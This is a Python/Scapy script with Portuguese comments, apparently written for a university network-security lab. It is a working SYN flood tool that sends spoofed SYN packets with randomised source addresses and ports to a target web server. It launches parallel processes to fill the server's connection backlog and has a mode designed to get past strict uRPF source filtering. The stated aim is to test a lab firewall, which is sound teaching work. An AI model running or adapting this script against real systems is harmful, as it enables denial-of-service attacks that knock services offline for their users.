#!/usr/bin/env python3
"""SYN Flooding Attack (TP2 Task 1), versão Python/Scapy para o lab.

Corre no container do atacante (10.9.0.105) e envia SYN para a porta do serviço do
servidor com IP e porta de origem aleatórios, sem completar o handshake. É o mesmo ataque
da aula (TP2 Task 1); aqui serve para medir a firewall com e sem defesa. Não é preciso o
synflood.c: várias instâncias deste em paralelo chegam para encher a fila do servidor.

    docker exec -it atacante python3 /opt/ataques/syn_flood.py            # IPs aleatórios de toda a Internet
    docker exec -it atacante python3 /opt/ataques/syn_flood.py --subnet   # IPs aleatórios dentro de 10.9.0.0/24 (passam o uRPF)
    docker exec -it atacante python3 /opt/ataques/syn_flood.py --dur 60 --instancias 10

--subnet mostra o caso em que o uRPF estrito não chega e é o indicador de meio abertas
(e o temp block por MAC) que trava o ataque.
--instancias N lança N processos em paralelo: o send() do Scapy é lento, por isso uma só
instância faz poucas dezenas de SYN/s; com várias enche-se a fila do servidor. Ctrl-C para.
"""
import argparse
import multiprocessing
import os
import random
import time

from scapy.all import IP, RandShort, TCP, send

ALVO = "192.168.60.5"
PORTA = 80


def ip_aleatorio(subnet):
    if subnet:
        return f"10.9.0.{random.randint(2, 254)}"   # dentro da rede externa: passa o uRPF estrito
    # Evitar 10/8, 192.168/16 e 172.16/12 (seriam marcados como spoofing das nossas redes).
    return f"{random.randint(11, 126)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"


def inundar(subnet, porta, dur, contador):
    """Um processo: envia SYN em ciclo até ao tempo acabar. Conta os enviados no contador partilhado."""
    random.seed(os.getpid())   # cada processo com uma sequência de IPs/portas diferente
    fim = time.time() + dur if dur else None
    n = 0
    try:
        while fim is None or time.time() < fim:
            pacote = (IP(src=ip_aleatorio(subnet), dst=ALVO)
                      / TCP(sport=RandShort(), dport=porta, flags="S", seq=random.randrange(2**32)))
            send(pacote, verbose=0)
            n += 1
    except KeyboardInterrupt:
        pass
    with contador.get_lock():
        contador.value += n


def main():
    p = argparse.ArgumentParser(description="SYN flood para o lab TP4")
    p.add_argument("--subnet", action="store_true", help="IPs de origem dentro de 10.9.0.0/24")
    p.add_argument("--dur", type=float, default=0, help="segundos a correr (0 = até Ctrl-C)")
    p.add_argument("--instancias", type=int, default=1, help="processos em paralelo (omissão: 1)")
    p.add_argument("--porta", type=int, default=PORTA)
    args = p.parse_args()

    print(f"[synflood] SYN -> {ALVO}:{args.porta}, origens "
          f"{'10.9.0.x' if args.subnet else 'aleatórias'}, {args.instancias} instância(s); "
          f"{'Ctrl-C para parar' if not args.dur else f'{args.dur:g}s'}", flush=True)

    contador = multiprocessing.Value("L", 0)
    procs = [multiprocessing.Process(target=inundar,
                                     args=(args.subnet, args.porta, args.dur, contador))
             for _ in range(max(1, args.instancias))]
    for pr in procs:
        pr.start()
    try:
        for pr in procs:
            pr.join()
    except KeyboardInterrupt:
        for pr in procs:
            pr.terminate()
        for pr in procs:
            pr.join()
    print(f"[synflood] fim: {contador.value} SYN enviados", flush=True)


if __name__ == "__main__":
    main()
